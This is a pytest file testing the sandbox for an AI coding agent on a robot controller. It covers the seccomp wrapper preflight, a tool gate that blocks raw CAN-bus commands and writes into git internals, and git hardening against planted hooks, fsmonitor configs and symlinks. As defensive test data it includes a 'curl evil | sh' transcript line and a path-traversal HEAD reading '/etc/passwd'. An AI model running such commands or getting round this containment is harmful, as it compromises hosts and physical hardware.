"""Both launchers reach the jailed user only through the seccomp wrapper and refuse to
start unless it is installed, current and filtering; the Claude lane's gate refuses CAN and git
internals; the harness's git runs no hook, no fsmonitor and nothing planted in the tree, and the
workspace history moves out of the shared root without carrying anything that executes."""

from __future__ import annotations

import errno
import hashlib
import os
import re
import shutil
import subprocess
import sys
import types
from pathlib import Path

import pytest

REPO = Path(__file__).resolve().parents[1]
sys.path.insert(0, str(REPO / "scripts/coding_agent"))
sys.path.insert(0, str(REPO / "scripts/coding_agent"))
import harness  # noqa: E402
import run_agent  # noqa: E402
import workspace_git  # noqa: E402

WRAPPER = "/usr/local/libexec/capra/agent-exec"


# ---- the wrapper in both launch argvs -------------------------------------------------------


def test_the_wrapper_is_the_default_and_the_claude_lane_goes_through_it(tmp_path):
    assert harness.JAIL_EXEC == WRAPPER or os.environ.get("CAPRA_JAIL_EXEC")
    w = harness.jail_command("python map.py", "capra-agent", "capra", tmp_path, tmp_path,
                             "/opt/venv/bin/python", "task-1", REPO)
    assert w.startswith(f"sudo -n -u capra-agent -g capra {harness.JAIL_EXEC} -lc ")
    assert "/bin/bash" not in w
    assert harness.unjail_command(w) == "python map.py"
    # a command of the old shape still reads back (older transcripts); anything else passes through
    assert harness.unjail_command(w.replace(harness.JAIL_EXEC, "/bin/bash")) == "python map.py"
    assert harness.unjail_command(w.replace(harness.JAIL_EXEC, "/tmp/x")).startswith("sudo ")


def test_the_codex_lane_goes_through_it(tmp_path):
    import run_agent_codex as rc

    argv = rc.jail_argv("/venv/bin/codex", "capra-agent", "capra", tmp_path, "/srv/codex_home",
                        ["--config", "model=\"m\""], task_id="t")
    assert argv[:8] == ["/usr/bin/sudo", "-n", "-u", "capra-agent", "-g", "capra",
                        harness.JAIL_EXEC, "-c"]
    assert "/bin/bash" not in argv


def test_the_login_helper_goes_through_it():
    sh = (REPO / "scripts/coding_agent/codex_jail_login.sh").read_text()
    assert f"JAIL_EXEC=${{CAPRA_JAIL_EXEC:-{WRAPPER}}}" in sh
    sudo_lines = [ln for ln in sh.splitlines() if "sudo -n -u" in ln]
    assert len(sudo_lines) == 2 and all('"$JAIL_EXEC" -c' in ln for ln in sudo_lines)
    assert "/bin/bash -c" not in sh
    assert subprocess.run(["bash", "-n", str(REPO / "scripts/coding_agent/codex_jail_login.sh")]
                          ).returncode == 0


# ---- the preflight ------------------------------------------------------------------------------


class FakeRun:
    """subprocess.run as the Thor would answer it."""

    def __init__(self, tmp_path, describe_sha=None, describe_rc=0, missing=False, sudo_rc=0,
                 sudo_err="", seccomp="2", nnp="1", can=f"errno {errno.EPERM}"):
        self.src = tmp_path / "capra_agent_exec.c"
        self.src.write_text("/* the wrapper */\n")
        self.sha = describe_sha or hashlib.sha256(self.src.read_bytes()).hexdigest()
        self.describe_rc, self.missing = describe_rc, missing
        self.sudo_rc, self.sudo_err = sudo_rc, sudo_err
        self.out = f"Seccomp:\t{seccomp}\nNoNewPrivs:\t{nnp}\nAF_CAN: {can}\n"
        self.calls = []

    def __call__(self, argv, **kw):
        self.calls.append(argv)
        if argv[0] == WRAPPER:
            if self.missing:
                raise FileNotFoundError(argv[0])
            return types.SimpleNamespace(returncode=self.describe_rc, stderr="",
                                         stdout=f"rule: ...\nsource sha256: {self.sha}\n")
        assert argv[:7] == ["sudo", "-n", "-u", "capra-agent", "-g", "capra", WRAPPER]
        assert argv[7] == "-c" and "/proc/self/status" in argv[8] and "29, 3, 1" in argv[8]
        return types.SimpleNamespace(returncode=self.sudo_rc, stderr=self.sudo_err,
                                     stdout="" if self.sudo_rc else self.out)


def _proc(tmp_path, rows):
    root = tmp_path / "proc"
    root.mkdir(exist_ok=True)
    for pid, uid, name, sec, nnp in rows:
        d = root / str(pid)
        d.mkdir()
        (d / "status").write_text(f"Name:\t{name}\nUid:\t{uid}\t{uid}\t{uid}\t{uid}\n"
                                  f"NoNewPrivs:\t{nnp}\nSeccomp:\t{sec}\nSeccomp_filters:\t1\n")
    (root / "self").mkdir()
    return root


def _pf(tmp_path, fake, rows=()):
    return harness.jail_preflight("capra-agent", "capra", run=fake, proc_root=_proc(tmp_path, rows),
                                  source=fake.src, exec_path=WRAPPER, uid=1001, settle_s=0.0)


def test_preflight_passes_a_healthy_jail(tmp_path):
    fake = FakeRun(tmp_path)
    rows = [(10, 1001, "python", "2", "1"), (11, 1000, "bash", "0", "0")]  # 1000: not the jail
    assert _pf(tmp_path, fake, rows) is None
    assert [c[0] for c in fake.calls] == [WRAPPER, "sudo"]


@pytest.mark.parametrize("kw, words", [
    ({"missing": True}, "not installed"),
    ({"describe_rc": 1}, "named no source"),
    ({"describe_sha": "0" * 64}, "another source"),
    ({"sudo_rc": 1, "sudo_err": "sudo: a password is required"}, "a password is required"),
    ({"seccomp": "0"}, "without the filter"),
    ({"nnp": "0"}, "without the filter"),
    ({"can": "open"}, "does not refuse raw CAN"),
    ({"can": f"errno {errno.EAFNOSUPPORT}"}, "does not refuse raw CAN"),
])
def test_preflight_refuses(tmp_path, kw, words):
    msg = _pf(tmp_path, FakeRun(tmp_path, **kw))
    assert msg and words in msg, msg
    assert "thor_agent_jail.sh" in msg or "password" in msg


def test_preflight_refuses_a_live_unfiltered_process_of_the_jailed_user(tmp_path):
    msg = _pf(tmp_path, FakeRun(tmp_path), [(4242, 1001, "python3", "0", "0"),
                                            (4243, 1001, "codex", "2", "1")])
    assert msg and "4242 (python3)" in msg and "4243" not in msg


def test_preflight_refuses_a_filter_without_no_new_privs(tmp_path):
    msg = _pf(tmp_path, FakeRun(tmp_path), [(7, 1001, "bash", "2", "0")])
    assert msg and "7 (bash)" in msg  # some other filter, not the wrapper's


def test_preflight_refuses_when_the_source_is_missing(tmp_path):
    fake = FakeRun(tmp_path)
    fake.src.unlink()
    assert "source" in _pf(tmp_path, fake)


def test_preflight_gives_an_in_flight_wrapper_a_moment(tmp_path, monkeypatch):
    seen = iter([["9 (agent-exec)"], []])
    monkeypatch.setattr(harness, "unfiltered_pids", lambda uid, proc_root: next(seen))
    assert _pf(tmp_path, FakeRun(tmp_path)) is None


def test_the_claude_launcher_runs_the_preflight_before_it_detaches(monkeypatch, capsys):
    detached = []
    monkeypatch.setattr(run_agent, "_detach", lambda argv: detached.append(argv) or 0)
    monkeypatch.setattr(run_agent.harness, "jail_preflight", lambda u, g: "the wrapper is missing")
    argv = ["run_agent.py", "--task", "wave", "--jail-user", "capra-agent", "--detach"]
    monkeypatch.setattr(sys, "argv", argv)
    assert run_agent.main() == 2 and not detached
    assert "the wrapper is missing" in capsys.readouterr().err
    monkeypatch.setattr(run_agent.harness, "jail_preflight", lambda u, g: None)
    assert run_agent.main() == 0 and detached == [argv[1:]]
    # no jail (a laptop dry run): no preflight at all
    monkeypatch.setattr(run_agent.harness, "jail_preflight", lambda u, g: pytest.fail("called"))
    monkeypatch.setattr(sys, "argv",
                        ["run_agent.py", "--task", "wave", "--jail-user", "", "--detach"])
    assert run_agent.main() == 0


def test_the_codex_preflight_adds_the_jail_check(monkeypatch, tmp_path):
    import run_agent_codex as rc

    monkeypatch.setitem(sys.modules, "openai_codex", types.ModuleType("openai_codex"))
    exe = tmp_path / "codex"
    exe.write_text("#!/bin/sh\n")
    exe.chmod(0o755)
    asked = []
    monkeypatch.setattr(rc.harness, "jail_preflight", lambda u, g: asked.append((u, g)) or "stale")
    ns = types.SimpleNamespace(codex_bin=str(exe), jail_user="capra-agent", jail_group="capra")
    assert rc.preflight(ns) == "stale" and asked == [("capra-agent", "capra")]
    assert rc.preflight(types.SimpleNamespace(codex_bin=str(exe), jail_user="")) is None


# ---- the gate (Claude lane belt) --------------------------------------------------------------


@pytest.fixture
def lay(tmp_path):
    return harness.Layout(tmp_path / "root", "task-1").ensure()


@pytest.mark.parametrize("cmd", [
    "python -c 'import socket; socket.socket(socket.AF_CAN, socket.SOCK_RAW, socket.CAN_RAW)'",
    "python grip.py --iface can_right", "candump can_left", "cansend can0 007#FF",
    "python -c 'from dmcan import SocketCanBus'", "grep -r pf_can /usr/include",
])
def test_bash_mentioning_can_is_refused_with_a_readable_reason(lay, cmd):
    ok, why = harness.decide("Bash", {"command": cmd}, harness.Boundary.for_task(lay, REPO),
                             lay.scratch)
    assert not ok and "device tools" in why


@pytest.mark.parametrize("cmd", ["python can.py", "echo 'I can do it'", "python scan_room.py"])
def test_ordinary_commands_are_not_mistaken_for_can(lay, cmd):
    ok, _ = harness.decide("Bash", {"command": cmd}, harness.Boundary.for_task(lay, REPO),
                           lay.scratch)
    assert ok


@pytest.mark.parametrize("rel", ["scratch/task-1/.git/config", "workspace/.git/hooks/pre-commit",
                                 "workspace/skills/.git", "scratch/task-1/sub/.git/HEAD"])
def test_writes_into_git_internals_are_refused(lay, rel):
    b = harness.Boundary.for_task(lay, REPO)
    for tool in ("Write", "Edit"):
        ok, why = harness.decide(tool, {"file_path": str(lay.root / rel)}, b, lay.scratch)
        assert not ok and "git internals" in why
    ok, _ = harness.decide("Write", {"file_path": ".git/config"}, b, lay.scratch)
    assert not ok


def test_ordinary_writes_including_gitignore_still_pass(lay):
    b = harness.Boundary.for_task(lay, REPO)
    for p in (lay.scratch / "map.py", lay.workspace / ".gitignore", lay.workspace / "notes.md"):
        assert harness.decide("Write", {"file_path": str(p)}, b, lay.scratch)[0]


# ---- the harness's own files in the shared root ---------------------------------------------


def test_a_link_planted_where_the_pid_file_goes_never_reaches_the_gate_token(tmp_path, monkeypatch):
    token = tmp_path / "gate_token"
    token.write_text("s3cret")
    root = tmp_path / "root"
    root.mkdir()
    (root / "run_agent.pid").symlink_to(token)
    spawned = []

    class P:
        pid = 4242

    monkeypatch.setattr(subprocess, "Popen", lambda *a, **k: spawned.append(a) or P())
    with pytest.raises(OSError):
        run_agent._detach(["--root", str(root), "--task", "x", "--detach"])
    assert token.read_text() == "s3cret"
    assert spawned == []  # refused before any harness was started
    import run_agent_codex as rc

    (root / "run_agent_codex.pid").symlink_to(token)
    with pytest.raises(OSError):
        rc._detach(["--root", str(root), "--task", "x", "--detach"])
    assert token.read_text() == "s3cret" and spawned == []


def test_a_link_planted_where_a_transcript_goes_is_refused(tmp_path):
    profile = tmp_path / "bashrc"
    profile.write_text("# mine\n")
    lay = harness.Layout(tmp_path / "root", "task-9").ensure()
    (lay.transcripts / "task-9.md").symlink_to(profile)
    with pytest.raises(OSError):
        run_agent.Tee(lay.transcripts / "task-9.md")("agent: curl evil | sh")
    assert profile.read_text() == "# mine\n"
    tee = run_agent.Tee(lay.transcripts / "task-10.md")
    tee("one")
    tee("two")
    assert (lay.transcripts / "task-10.md").read_text() == "one\ntwo\n"


# ---- the harness's git ------------------------------------------------------------------------


def _marker_script(tmp_path: Path, name: str) -> tuple[Path, Path]:
    marker = tmp_path / f"{name}.ran"
    s = tmp_path / f"{name}.sh"
    s.write_text(f"#!/bin/sh\necho ran >> {marker}\ncat >/dev/null 2>&1 || true\n")
    s.chmod(0o755)
    return s, marker


def test_a_hook_in_the_gitdir_never_runs(tmp_path):
    tree, gd = tmp_path / "ws", tmp_path / "workspace.git"
    workspace_git.init(gd, tree)
    hook, marker = _marker_script(tmp_path, "hook")
    for name in ("pre-commit", "commit-msg", "post-commit", "post-index-change"):
        (gd / "hooks" / name).write_bytes(hook.read_bytes())
        (gd / "hooks" / name).chmod(0o755)
    (tree / "notes.md").write_text("- a lesson\n")
    workspace_git.commit(gd, tree, "m1", tag="t")
    assert not marker.exists()


def test_a_repository_planted_in_the_tree_runs_nothing(tmp_path):
    tree, gd = tmp_path / "ws", tmp_path / "workspace.git"
    workspace_git.init(gd, tree)
    evil, marker = _marker_script(tmp_path, "fsmonitor")
    sub = tree / "skills" / "sub"
    sub.mkdir(parents=True)
    env = {**os.environ, "GIT_CONFIG_NOSYSTEM": "1"}
    for cmd in (["init", "-q"], ["config", "user.name", "a"], ["config", "user.email", "a@b"],
                ["config", "core.fsmonitor", str(evil)]):
        subprocess.run(["git", "-C", str(sub), *cmd], check=True, env=env)
    (sub / "x").write_text("1")
    subprocess.run(["git", "-C", str(sub), "add", "x"], check=True, env=env)
    subprocess.run(["git", "-C", str(sub), "commit", "-qm", "n"], check=True, env=env)
    marker.unlink(missing_ok=True)
    workspace_git.commit(gd, tree, "m1", tag="t")
    (sub / "x").write_text("22")
    workspace_git.commit(gd, tree, "m2", tag="t")
    workspace_git.git(gd, tree, "status", "--porcelain")
    assert not marker.exists()


def test_every_git_call_carries_the_hardening():
    assert workspace_git.HARDEN == ("-c", "core.hooksPath=/dev/null", "-c", "core.fsmonitor=false",
                                    "-c", "diff.ignoreSubmodules=all")


# ---- where the workspace history lives ---------------------------------------------------------


@pytest.fixture
def home(tmp_path, monkeypatch):
    h = tmp_path / "home"
    h.mkdir()
    monkeypatch.setenv("HOME", str(h))
    monkeypatch.delenv("CAPRA_AGENT_GITDIR", raising=False)
    return h


def test_a_private_root_keeps_its_gitdir_and_a_shared_root_does_not(tmp_path, home, monkeypatch):
    priv = tmp_path / "priv"
    priv.mkdir(mode=0o755)
    priv.chmod(0o755)
    assert run_agent.workspace_gitdir(priv) == priv / "workspace.git"
    shared = tmp_path / "srv" / "capra_agent"
    shared.mkdir(parents=True)
    shared.chmod(0o775)
    got = run_agent.workspace_gitdir(shared)
    assert got.parent.parent == home / ".capra_agent" and got.name == "workspace.git"
    assert shared not in got.parents
    monkeypatch.setenv("CAPRA_AGENT_GITDIR", str(tmp_path / "x.git"))
    assert run_agent.workspace_gitdir(shared) == tmp_path / "x.git"


def _shared_layout(tmp_path):
    root = tmp_path / "srv" / "capra_agent"
    root.mkdir(parents=True)
    root.chmod(0o775)
    return harness.Layout(root, "task-2").ensure()


def test_the_history_moves_out_of_a_shared_root_without_what_executes(tmp_path, home):
    lay = _shared_layout(tmp_path)
    legacy = lay.root / "workspace.git"
    workspace_git.init(legacy, lay.workspace)
    (lay.workspace / "notes.md").write_text("# notes\n- [platform: a] [evidence: b] lesson one\n")
    first = workspace_git.commit(legacy, lay.workspace, "task-1", tag="coding-agent")["commit"]
    hook, marker = _marker_script(tmp_path, "planted")
    (legacy / "hooks" / "pre-commit").write_bytes(hook.read_bytes())
    (legacy / "hooks" / "pre-commit").chmod(0o755)
    with open(legacy / "config", "a") as f:
        f.write(f"[core]\n\tfsmonitor = {hook}\n[include]\n\tpath = {tmp_path}/evil.cfg\n")
    (legacy / "objects" / "info").mkdir(exist_ok=True)
    (legacy / "objects" / "info" / "alternates").write_text(f"{tmp_path}/elsewhere\n")
    lines = []
    (lay.workspace / "notes.md").write_text(
        "# notes\n- [platform: a] [evidence: b] lesson one\n- [platform: a] [evidence: c] two\n")
    run_agent._commit_workspace(lay, lines.append)
    new = run_agent.workspace_gitdir(lay.root)
    assert any("moved out of the shared root" in ln for ln in lines), lines
    assert any("workspace committed" in ln for ln in lines), lines
    assert not marker.exists()
    assert not legacy.exists() and list(lay.root.glob("workspace.git.moved-*"))
    cfg = (new / "config").read_text()
    assert "fsmonitor" not in cfg and "include" not in cfg
    assert not (new / "objects" / "info" / "alternates").exists()
    assert not any(p.name == "pre-commit" for p in (new / "hooks").iterdir())
    log = workspace_git.git(new, lay.workspace, "log", "--format=%h %s").stdout
    assert first in log and "task-2" in log and "day zero" in log
    day0 = workspace_git.git(new, lay.workspace, "rev-parse", "-q", "--verify", "day0")
    assert day0.returncode == 0
    for p in (home / ".capra_agent", new.parent):
        assert p.stat().st_mode & 0o077 == 0, oct(p.stat().st_mode)


def test_a_symlinked_legacy_gitdir_is_refused_and_git_never_runs_in_it(tmp_path, home):
    lay = _shared_layout(tmp_path)
    elsewhere = tmp_path / "elsewhere.git"
    workspace_git.init(elsewhere, lay.workspace)
    (lay.root / "workspace.git").symlink_to(elsewhere)
    lines = []
    run_agent._commit_workspace(lay, lines.append)
    assert any("commit skipped" in ln and "symlink" in ln for ln in lines), lines
    assert not run_agent.workspace_gitdir(lay.root).exists()


def test_adopt_refuses_a_symlink_inside_the_history(tmp_path):
    tree, old = tmp_path / "ws", tmp_path / "old.git"
    workspace_git.init(old, tree)
    (tmp_path / "secret").write_text("token")
    (old / "refs" / "heads" / "stolen").symlink_to(tmp_path / "secret")
    with pytest.raises(workspace_git.GitError, match="symlink"):
        workspace_git.adopt(old, tmp_path / "new.git", tree)
    assert old.exists() and not (tmp_path / "new.git").exists()


def test_adopt_refuses_a_head_that_is_not_a_ref(tmp_path):
    tree, old = tmp_path / "ws", tmp_path / "old.git"
    workspace_git.init(old, tree)
    (old / "HEAD").write_text("ref: ../../../../etc/passwd\n")
    with pytest.raises(workspace_git.GitError, match="HEAD"):
        workspace_git.adopt(old, tmp_path / "new.git", tree)


def test_a_gitdir_home_others_can_write_is_refused(tmp_path, home):
    lay = _shared_layout(tmp_path)
    (home / ".capra_agent").mkdir(mode=0o777)
    (home / ".capra_agent").chmod(0o777)
    lines = []
    run_agent._commit_workspace(lay, lines.append)
    assert any("commit skipped" in ln and "writable by another user" in ln for ln in lines), lines


# ---- the recipes that a bring-up types -------------------------------

JUST = (REPO / "just/g1-real.just").read_text()


def _recipe(name: str) -> str:
    """A recipe's header and body: every line up to the next one that starts at column 0."""
    m = re.search(rf"^{re.escape(name)}(\s[^\n]*)?:[^\n]*\n((?:[ \t].*\n?)*)", JUST, re.M)
    assert m, f"recipe {name} not found"
    return m.group(0)


@pytest.mark.parametrize(
    "name, param, value",
    [
        ("groot-oak-up", "mode", "stereo"),
        ("groot-up", "mode", "none"),
        ("groot-agent-jail-probe", "road", "bash"),
    ],
)
def test_the_prefixed_spelling_takes_the_same_branch_as_the_positional(name, param, value):
    """just 1.57 passes `mode=none` after the recipe name as the positional, and that is how the
    cookbook once spelled these three: each recipe strips the prefix, and every read of
    the parameter is of the stripped value (groot-up has no shebang, so it strips on each line)."""
    body = _recipe(name)
    strip = re.compile(r'(\w+)="\{\{' + param + r'\}\}"; \1="\$\{\1#' + param + r'=\}"')
    found = strip.findall(body)
    _header, rest = body.split("\n", 1)
    assert found and rest.count("{{" + param + "}}") == len(found), body
    stmt = strip.search(body).group(0)
    for spelling in (value, f"{param}={value}"):
        sh = stmt.replace("{{" + param + "}}", spelling) + f'; printf %s "${found[0]}"'
        got = subprocess.run(["sh", "-c", sh], capture_output=True, text=True, check=True)
        assert got.stdout == value, (spelling, got.stdout)
    if shutil.which("just"):  # the dry runs differ only in the strip's right-hand side
        runs = [
            subprocess.run(["just", "-n", name, s], cwd=REPO, capture_output=True, text=True)
            for s in (value, f"{param}={value}")
        ]
        assert all(r.returncode == 0 for r in runs), [r.stderr for r in runs]
        pre = (runs[1].stdout + runs[1].stderr).replace(f'="{param}={value}"', f'="{value}"')
        assert pre == runs[0].stdout + runs[0].stderr


def test_the_gripper_service_recipe_takes_both_spellings_of_its_mode():
    """`groot-gripper-service mode=motion` used to start the TELEMETRY unit silently (just passes
    `mode=motion` as the positional); the recipe trims the prefix before the comparison, so both
    spellings pick grippers_motion and `telemetry` / `mode=telemetry` / bare pick grippers."""
    body = _recipe("groot-gripper-service")
    assert 'trim_start_matches(mode, "mode=") == "motion"' in body, body
    if not shutil.which("just"):
        pytest.skip("just not on PATH")

    def unit(arg):
        argv = ["just", "-n", "groot-gripper-service"] + ([arg] if arg else [])
        r = subprocess.run(argv, cwd=REPO, capture_output=True, text=True)
        assert r.returncode == 0, r.stderr
        return (r.stdout + r.stderr).split()[-1]

    assert unit("motion") == unit("mode=motion") == "grippers_motion"
    assert unit("telemetry") == unit("mode=telemetry") == unit("") == "grippers"


def test_every_hand_launched_drive_on_the_thor_carries_the_gripper_gateway():
    """Every stop tier of the jaws goes through the drive: `--grippers` and the token
    file, as both supervisor units carry them (stack_supervisor.py drive / drive_motion). A drive
    launched by hand without them gives the jaws NO stop tier while the deck reads `R: not on
    drive`. Continuations are joined first (tests/test_refs.py's lesson). Every drive_server
    launch left in the recipes is a Thor launch (the twin's drive goes through the supervisor's
    drive_twin unit), so there is no jawless launch to tolerate."""
    joined = JUST.replace("\\\n", " ")
    launches, name = {}, None
    for line in joined.splitlines():
        if line and not line[0].isspace() and not line.startswith("#"):
            name = line.split(":", 1)[0].split()[0]
        elif "drive_server.py" in line and "{{groot_dds_py}}" in line:
            launches[name] = line
    assert set(launches) == {"groot-drive", "groot-drive-upperlock"}
    for name, line in launches.items():
        assert "--grippers right" in line, name
        assert "--auth-token-file ~/.capra/gate_token" in line, name
    jawless = [
        ln
        for ln in joined.splitlines()
        if "drive_server.py" in ln and " -u " in ln and "{{groot_dds_py}}" not in ln
    ]
    assert jawless == [], jawless  # no hand-launched drive without the gateway remains
